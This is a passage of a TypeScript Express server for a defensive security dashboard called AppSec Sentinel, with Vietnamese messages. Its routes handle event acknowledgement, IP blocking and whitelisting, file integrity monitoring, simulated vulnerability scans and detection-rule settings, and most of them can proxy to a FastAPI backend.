        isSimulated: true,
      };
      state.events.unshift(fimEvent);
      saveState(state);
      broadcast('snapshot', computeSnapshot());
      res.json({ ok: true, scenario, event: fimEvent, snapshot: computeSnapshot() });
      return;
    }

    res.status(400).json({ error: 'Kịch bản mô phỏng không hợp lệ.' });
  });

  app.patch('/api/events/:id', requireAuth, asyncHandler(async (req: Request, res: Response) => {
    const { id } = req.params;
    const { action } = req.body as { action?: 'acknowledge' | 'block_ip' };

    if (activeDataMode === 'fastapi' && FASTAPI_BACKEND_URL) {
      try {
        const resp = await callFastApi(`/api/v1/events/${encodeURIComponent(id)}`, {
          method: 'PATCH',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({ action }),
        });
        const data = (await resp.json().catch(() => ({}))) as { detail?: string; error?: string; [k: string]: unknown };
        const snapshot = await resolveCurrentSnapshot();
        if (resp.ok && data.ok !== false) broadcast('snapshot', snapshot);
        res.status(resp.status).json({
          ...data,
          ok: resp.ok && data.ok !== false,
          error: data.detail || data.error,
          snapshot,
        });
        return;
      } catch {
        res.status(502).json({ error: 'Không kết nối được FastAPI backend.' });
        return;
      }
    }

    const event = state.events.find((e) => e.id === id);
    if (!event) {
      res.status(404).json({ error: 'Không tìm thấy sự kiện.' });
      return;
    }

    if (action === 'acknowledge') {
      event.status = 'Acknowledged';
      saveState(state);
      broadcast('snapshot', computeSnapshot());
      res.json({ ok: true, event, snapshot: computeSnapshot() });
      return;
    }

    if (action === 'block_ip') {
      const result = applyBlockIp({
        ip: event.sourceIp,
        reason: `Chặn từ sự kiện ${event.id}: ${event.attackType}`,
        triggerType: 'Manual',
        attackType: event.attackType,
        layer: event.attackType === 'DDoS' ? 'Firewall iptables' : 'WAF Nginx',
        ttlMinutes: 60,
      });
      if (result.blocked) {
        event.status = 'Blocked';
        event.autoBlocked = true;
      }
      saveState(state);
      broadcast('snapshot', computeSnapshot());
      res.json({
        ok: result.blocked,
        message: result.skippedReason,
        event,
        snapshot: computeSnapshot(),
      });
      return;
    }

    res.status(400).json({ error: 'Hành động không hợp lệ.' });
  }));

  app.post('/api/firewall/block', requireAuth, asyncHandler(async (req: Request, res: Response) => {
    const { ip, reason, layer, ttlMinutes } = req.body as {
      ip?: string;
      reason?: string;
      layer?: EnforcementLayer;
      ttlMinutes?: number;
    };
    const trimmedIp = (ip || '').trim();
    if (!trimmedIp || net.isIP(trimmedIp) === 0) {
      res.status(400).json({ error: 'Địa chỉ IP không đúng định dạng IPv4 hoặc IPv6.' });
      return;
    }
    if (activeDataMode === 'fastapi' && FASTAPI_BACKEND_URL) {
      try {
        const resp = await callFastApi('/api/v1/firewall/block', {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({
            ip: trimmedIp,
            reason: (reason || '').trim() || 'Chặn thủ công qua SOC',
            layer: layer || 'WAF Nginx',
            ttl_minutes: Number.isFinite(ttlMinutes) ? Number(ttlMinutes) : 60,
          }),
        });
        const data = (await resp.json().catch(() => ({}))) as { detail?: string; error?: string; [k: string]: unknown };
        const snapshot = await resolveCurrentSnapshot();
        if (resp.ok) broadcast('snapshot', snapshot);
        res.status(resp.status).json({
          ...data,
          error: data.detail || data.error,
          snapshot,
        });
        return;
      } catch {
        res.status(502).json({ error: 'Không kết nối được FastAPI backend.' });
        return;
      }
    }
    const result = applyBlockIp({
      ip: trimmedIp,
      reason: (reason || '').trim() || 'Chặn thủ công bởi quản trị viên SOC',
      triggerType: 'Manual',
      attackType: 'Policy',
      layer: layer || 'WAF Nginx',
      ttlMinutes: Number.isFinite(ttlMinutes) ? Number(ttlMinutes) : 60,
    });
    if (!result.blocked) {
      res.status(409).json({ error: result.skippedReason });
      return;
    }
    broadcast('snapshot', computeSnapshot());
    res.json({ ok: true, entry: result.entry, snapshot: computeSnapshot() });
  }));

  app.delete('/api/firewall/block/:ip', requireAuth, asyncHandler(async (req: Request, res: Response) => {
    let targetIp = '';
    try {
      targetIp = decodeURIComponent(req.params.ip);
    } catch {
      res.status(400).json({ error: 'Tham số IP không hợp lệ.' });
      return;
    }
    if (activeDataMode === 'fastapi' && FASTAPI_BACKEND_URL) {
      try {
        const resp = await callFastApi(`/api/v1/firewall/block/${encodeURIComponent(targetIp)}`, {
          method: 'DELETE',
        });
        const data = (await resp.json().catch(() => ({}))) as { detail?: string; error?: string };
        const snapshot = await resolveCurrentSnapshot();
        if (resp.ok) broadcast('snapshot', snapshot);
        res.status(resp.status).json({
          ok: resp.ok,
          error: data.detail || data.error,
          snapshot,
        });
        return;
      } catch {
        res.status(502).json({ error: 'Không kết nối được FastAPI backend.' });
        return;
      }
    }
    state.blockedIps = state.blockedIps.filter((item) => item.ip !== targetIp);
    saveState(state);
    broadcast('snapshot', computeSnapshot());
    res.json({ ok: true, snapshot: computeSnapshot() });
  }));

  app.post('/api/firewall/resync', requireAuth, asyncHandler(async (_req: Request, res: Response) => {
    if (activeDataMode === 'fastapi' && FASTAPI_BACKEND_URL) {
      try {
        const resp = await callFastApi('/api/v1/firewall/resync', { method: 'POST' });
        const data = (await resp.json().catch(() => ({}))) as { detail?: string; error?: string; [k: string]: unknown };
        const snapshot = await resolveCurrentSnapshot();
        if (resp.ok) broadcast('snapshot', snapshot);
        res.status(resp.status).json({
          ...data,
          ok: resp.ok,
          error: data.detail || data.error,
          snapshot,
        });
        return;
      } catch {
        res.status(502).json({ error: 'Không kết nối được FastAPI backend.' });
        return;
      }
    }
    expireBlockedIps();
    const snapshot = computeSnapshot();
    broadcast('snapshot', snapshot);
    res.json({ ok: true, snapshot });
  }));

  app.post('/api/firewall/whitelist', requireAuth, asyncHandler(async (req: Request, res: Response) => {
    const { ip, label } = req.body as { ip?: string; label?: string };
    const trimmedIp = (ip || '').trim();
    if (!trimmedIp || net.isIP(trimmedIp) === 0) {
      res.status(400).json({ error: 'Địa chỉ IP không đúng định dạng IPv4 hoặc IPv6.' });
      return;
    }
    if (activeDataMode === 'fastapi' && FASTAPI_BACKEND_URL) {
      try {
        const resp = await callFastApi('/api/v1/firewall/whitelist', {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({ ip: trimmedIp, label: (label || '').trim() || 'IP tin cậy' }),
        });
        const data = (await resp.json().catch(() => ({}))) as { detail?: string; error?: string };
        const snapshot = await resolveCurrentSnapshot();
        if (resp.ok) broadcast('snapshot', snapshot);
        res.status(resp.status).json({
          ok: resp.ok,
          error: data.detail || data.error,
          snapshot,
        });
        return;
      } catch {
        res.status(502).json({ error: 'Không kết nối được FastAPI backend.' });
        return;
      }
    }
    if (!state.whitelist.some((w) => w.ip === trimmedIp)) {
      state.whitelist.unshift({
        ip: trimmedIp,
        label: (label || '').trim() || 'IP tin cậy',
        addedAt: new Date().toISOString(),
      });
    }
    state.blockedIps = state.blockedIps.filter((b) => b.ip !== trimmedIp);
    saveState(state);
    broadcast('snapshot', computeSnapshot());
    res.json({ ok: true, snapshot: computeSnapshot() });
  }));

  app.delete('/api/firewall/whitelist/:ip', requireAuth, asyncHandler(async (req: Request, res: Response) => {
    let targetIp = '';
    try {
      targetIp = decodeURIComponent(req.params.ip);
    } catch {
      res.status(400).json({ error: 'Tham số IP không hợp lệ.' });
      return;
    }
    if (activeDataMode === 'fastapi' && FASTAPI_BACKEND_URL) {
      try {
        const resp = await callFastApi(`/api/v1/firewall/whitelist/${encodeURIComponent(targetIp)}`, {
          method: 'DELETE',
        });
        const data = (await resp.json().catch(() => ({}))) as { detail?: string; error?: string };
        const snapshot = await resolveCurrentSnapshot();
        if (resp.ok) broadcast('snapshot', snapshot);
        res.status(resp.status).json({
          ok: resp.ok,
          error: data.detail || data.error,
          snapshot,
        });
        return;
      } catch {
        res.status(502).json({ error: 'Không kết nối được FastAPI backend.' });
        return;
      }
    }
    state.whitelist = state.whitelist.filter((w) => w.ip !== targetIp);
    saveState(state);
    broadcast('snapshot', computeSnapshot());
    res.json({ ok: true, snapshot: computeSnapshot() });
  }));

  app.post('/api/fim', requireAuth, asyncHandler(async (req: Request, res: Response) => {
    const { path: filePath, service } = req.body as { path?: string; service?: string };
    const cleanPath = (filePath || '').trim();
    if (!cleanPath) {
      res.status(400).json({ error: 'Vui lòng nhập đường dẫn tệp cần giám sát.' });
      return;
    }

    if (activeDataMode === 'fastapi' && FASTAPI_BACKEND_URL) {
      try {
        const resp = await callFastApi('/api/v1/fim', {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({
            path: cleanPath,
            service: (service || '').trim() || 'Watched App Service',
          }),
        });
        const data = (await resp.json().catch(() => ({}))) as { detail?: string; error?: string; [k: string]: unknown };
        const snapshot = await resolveCurrentSnapshot();
        if (resp.ok) broadcast('snapshot', snapshot);
        res.status(resp.status).json({
          ...data,
          ok: resp.ok,
          error: data.detail || data.error,
          snapshot,
        });
        return;
      } catch {
        res.status(502).json({ error: 'Không kết nối được FastAPI backend.' });
        return;
      }
    }

    if (state.fimFiles.some((f) => f.path === cleanPath)) {
      res.status(409).json({ error: 'Đường dẫn tệp này đã có trong danh sách giám sát FIM.' });
      return;
    }
    const hash = sha256(`baseline-${cleanPath}-${Date.now()}`);
    const entry: FimFileEntry = {
      id: generateUniqueId('FIM', new Set(state.fimFiles.map((f) => f.id))),
      path: cleanPath,
      service: (service || '').trim() || 'Watched App Service',
      baselineSha256: hash,
      currentSha256: hash,
      lastChecked: new Date().toISOString(),
      status: 'Verified',
      isSimulated: true,
    };
    state.fimFiles.push(entry);
    saveState(state);
    broadcast('snapshot', computeSnapshot());
    res.json({ ok: true, isSimulated: true, file: entry, snapshot: computeSnapshot() });
  }));

  app.post('/api/fim/scan', requireAuth, asyncHandler(async (_req: Request, res: Response) => {
    if (activeDataMode === 'fastapi' && FASTAPI_BACKEND_URL) {
      try {
        const resp = await callFastApi('/api/v1/fim/scan', { method: 'POST' });
        const data = (await resp.json().catch(() => ({}))) as {
          checked_count?: number;
          modified_count?: number;
          missing_count?: number;
          detail?: string;
          error?: string;
        };
        const snapshot = await resolveCurrentSnapshot();
        if (resp.ok) broadcast('snapshot', snapshot);
        res.status(resp.status).json({
          ok: resp.ok,
          checkedCount: data.checked_count ?? 0,
          modifiedCount: data.modified_count ?? 0,
          missingCount: data.missing_count ?? 0,
          error: data.detail || data.error,
          snapshot,
        });
        return;
      } catch {
        res.status(502).json({ error: 'Không kết nối được FastAPI backend.' });
        return;
      }
    }
    const now = new Date().toISOString();
    for (const file of state.fimFiles) {
      file.lastChecked = now;
    }
    saveState(state);
    broadcast('snapshot', computeSnapshot());
    res.json({ ok: true, isSimulated: true, checkedCount: state.fimFiles.length, snapshot: computeSnapshot() });
  }));

  app.post('/api/fim/:id/restore', requireAuth, asyncHandler(async (req: Request, res: Response) => {
    const { mode } = req.body as {
      mode?: 'recheck_file' | 'accept_new_baseline' | 'restore_baseline' | 'reset_simulation';
    };
    const normalizedMode = mode === 'accept_new_baseline' ? 'accept_new_baseline' : 'recheck_file';

    if (activeDataMode === 'fastapi' && FASTAPI_BACKEND_URL) {
      try {
        const resp = await callFastApi(`/api/v1/fim/${encodeURIComponent(req.params.id)}/restore`, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({ mode: normalizedMode }),
        });
        const data = (await resp.json().catch(() => ({}))) as {
          detail?: string;
          error?: string;
          message?: string;
          [k: string]: unknown;
        };
        const snapshot = await resolveCurrentSnapshot();
        if (resp.ok) broadcast('snapshot', snapshot);
        res.status(resp.status).json({
          ...data,
          ok: resp.ok,
          error: data.detail || data.error,
          snapshot,
        });
        return;
      } catch {
        res.status(502).json({ error: 'Không kết nối được FastAPI backend.' });
        return;
      }
    }

    const file = state.fimFiles.find((f) => f.id === req.params.id);
    if (!file) {
      res.status(404).json({ error: 'Không tìm thấy tệp FIM.' });
      return;
    }
    if (normalizedMode === 'accept_new_baseline') {
      file.baselineSha256 = file.currentSha256;
    } else {
      file.currentSha256 = file.baselineSha256;
    }
    file.status = 'Verified';
    file.changedBy = undefined;
    file.lastChecked = new Date().toISOString();
    saveState(state);
    broadcast('snapshot', computeSnapshot());
    res.json({ ok: true, isSimulated: true, file, snapshot: computeSnapshot() });
  }));

  app.post('/api/vulns/scan', requireAuth, asyncHandler(async (_req: Request, res: Response) => {
    if (activeDataMode === 'fastapi' && FASTAPI_BACKEND_URL) {
      try {
        const resp = await callFastApi('/api/v1/vulns/scan', { method: 'POST' });
        const data = (await resp.json().catch(() => ({}))) as {
          added_count?: number;
          resolved_count?: number;
          findings?: unknown[];
          detail?: string;
          error?: string;
        };
        const snapshot = await resolveCurrentSnapshot();
        if (!resp.ok) {
          res.status(resp.status).json({
            ok: false,
            error: data.detail || data.error || `Quét lỗ hổng thất bại (HTTP ${resp.status}).`,
            snapshot,
          });
          return;
        }
        broadcast('snapshot', snapshot);
        res.status(resp.status).json({
          ok: true,
          addedCount: data.added_count ?? 0,
          resolvedCount: data.resolved_count ?? 0,
          total: data.findings?.length ?? 0,
          snapshot,
        });
        return;
      } catch {
        res.status(502).json({ error: 'Không kết nối được FastAPI backend.' });
        return;
      }
    }
    const now = new Date().toISOString();
    const extraId = 'CVE-2024-47874';
    let addedCount = 0;
    if (!state.vulns.some((v) => v.cveId === extraId)) {
      state.vulns.unshift({
        id: generateUniqueId('VULN', new Set(state.vulns.map((v) => v.id))),
        cveId: extraId,
        title: 'Starlette < 0.40.0 có nguy cơ cạn kiệt bộ nhớ khi phân tích multipart form lớn',
        component: 'starlette==0.38.6 (fastapi dependency)',
        cvss: 8.7,
        severity: 'High',
        remediation: 'Nâng cấp fastapi>=0.115.6 và starlette>=0.40.0 trong requirements.txt.',
        status: 'Open',
        detectedAt: now,
      });
      addedCount = 1;
    }
    saveState(state);
    broadcast('snapshot', computeSnapshot());
    res.json({ ok: true, isSimulated: true, addedCount, total: state.vulns.length, snapshot: computeSnapshot() });
  }));

  app.patch('/api/vulns/:id', requireAuth, asyncHandler(async (req: Request, res: Response) => {
    if (activeDataMode === 'fastapi' && FASTAPI_BACKEND_URL) {
      try {
        const resp = await callFastApi(`/api/v1/vulns/${encodeURIComponent(req.params.id)}`, {
          method: 'PATCH',
        });
        const data = (await resp.json().catch(() => ({}))) as { detail?: string; error?: string; [k: string]: unknown };
        const snapshot = await resolveCurrentSnapshot();
        if (resp.ok) broadcast('snapshot', snapshot);
        res.status(resp.status).json({
          ...data,
          ok: resp.ok,
          error: data.detail || data.error,
          snapshot,
        });
        return;
      } catch {
        res.status(502).json({ error: 'Không kết nối được FastAPI backend.' });
        return;
      }
    }
    const vuln = state.vulns.find((v) => v.id === req.params.id);
    if (!vuln) {
      res.status(404).json({ error: 'Không tìm thấy lỗ hổng.' });
      return;
    }
    vuln.status = vuln.status === 'Open' ? 'Mitigated' : 'Open';
    saveState(state);
    broadcast('snapshot', computeSnapshot());
    res.json({ ok: true, vuln, snapshot: computeSnapshot() });
  }));

  app.patch('/api/rules/:id', requireAuth, asyncHandler(async (req: Request, res: Response) => {
    const { enabled, autoBlock, thresholdValue, blockTtlMinutes } = req.body as {
      enabled?: boolean;
      autoBlock?: boolean;
      thresholdValue?: number;
      blockTtlMinutes?: number;
    };
    if (activeDataMode === 'fastapi' && FASTAPI_BACKEND_URL) {
      try {
        const resp = await callFastApi(`/api/v1/rules/${encodeURIComponent(req.params.id)}`, {
          method: 'PATCH',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({
            enabled,
            auto_block: autoBlock,
            threshold_value: thresholdValue,
            block_ttl_minutes: blockTtlMinutes,
          }),
        });
        const data = (await resp.json().catch(() => ({}))) as { detail?: string; error?: string };
        const snapshot = await resolveCurrentSnapshot();
        if (resp.ok) broadcast('snapshot', snapshot);
        res.status(resp.status).json({
          ok: resp.ok,
          error: data.detail || data.error,
          snapshot,
        });
        return;
      } catch {
        res.status(502).json({ error: 'Không kết nối được FastAPI backend.' });
        return;
      }
    }
    const rule = state.rules.find((r) => r.id === req.params.id);
    if (!rule) {
      res.status(404).json({ error: 'Không tìm thấy quy tắc.' });
      return;
    }
    if (typeof enabled === 'boolean') rule.enabled = enabled;
    if (typeof autoBlock === 'boolean') rule.autoBlock = autoBlock;
    if (typeof thresholdValue === 'number' && Number.isFinite(thresholdValue) && thresholdValue >= 1 && thresholdValue <= 10000) {
      rule.thresholdValue = Math.round(thresholdValue);
      if (rule.attackType === 'Brute-force') {
        rule.thresholdText = `> ${rule.thresholdValue} lần thất bại / ${rule.windowSeconds} giây`;
      } else if (rule.attackType === 'DDoS') {
        rule.thresholdText = `> ${rule.thresholdValue} request / ${rule.windowSeconds} giây`;
      }
    }
    if (typeof blockTtlMinutes === 'number' && Number.isFinite(blockTtlMinutes) && blockTtlMinutes >= 0 && blockTtlMinutes <= 525600) {
      rule.blockTtlMinutes = Math.round(blockTtlMinutes);
    }
    saveState(state);
    broadcast('snapshot', computeSnapshot());
    res.json({ ok: true, rule, snapshot: computeSnapshot() });
  }));

  app.patch('/api/roadmap/:taskId', requireAuth, (req: Request, res: Response) => {
    const task = state.roadmap.find((t) => t.id === req.params.taskId);
    if (!task) {
      res.status(404).json({ error: 'Không tìm thấy hạng mục lộ trình.' });
      return;
    }
    task.completed = !task.completed;
    saveState(state);
    broadcast('snapshot', computeSnapshot());
    res.json({ ok: true, task, snapshot: computeSnapshot() });
  });

  app.post('/api/reset', requireAuth, (_req: Request, res: Response) => {
    if (activeDataMode === 'fastapi' && FASTAPI_BACKEND_URL) {
      res.status(400).json({ error: 'Chức năng đặt lại dữ liệu mẫu chỉ áp dụng cho Chế độ Mô phỏng.' });
      return;
    }
    const fresh = createInitialState();
    state.events = fresh.events;
    state.blockedIps = fresh.blockedIps;
    state.whitelist = fresh.whitelist;
    state.fimFiles = fresh.fimFiles;
    state.vulns = fresh.vulns;
    state.rules = fresh.rules;
    state.trafficSeries = fresh.trafficSeries;
    state.roadmap = fresh.roadmap;
    slidingWindows.clear();
    saveState(state);
    broadcast('snapshot', computeSnapshot());
    res.json({ ok: true, snapshot: computeSnapshot() });
  });

  app.use((err: unknown, _req: Request, res: Response, _next: NextFunction) => {
    if (err instanceof PersistenceError) {
      res.status(500).json({ error: err.message });
      return;
    }
    console.error('[EXPRESS] Unhandled route error:', err);
    res.status(500).json({ error: 'Lỗi nội bộ máy chủ.' });
  });

  if (process.env.NODE_ENV !== 'production') {
    const { createServer: createViteServer } = await import('vite');
    const vite = await createViteServer({
      server: { middlewareMode: true },
      appType: 'spa',
    });
    app.use(vite.middlewares);
  } else {
    const distDir = path.resolve(process.cwd(), 'dist');
    app.use(express.static(distDir));
    app.get('*', (_req: Request, res: Response) => {
      res.sendFile(path.join(distDir, 'index.html'));
    });
  }

  if (IS_PRODUCTION && hasDirectTlsCertificates()) {
    const cert = fs.readFileSync(TLS_CERT_PATH);
    const key = fs.readFileSync(TLS_KEY_PATH);
    https.createServer({ cert, key }, app).listen(PORT, '0.0.0.0', () => {
      console.log(`AppSec Sentinel HTTPS server listening on https://0.0.0.0:${PORT}`);
    });
  } else {
    http.createServer(app).listen(PORT, '0.0.0.0', () => {
      console.log(`AppSec Sentinel server listening on http://0.0.0.0:${PORT}`);
    });
  }
}

startServer();
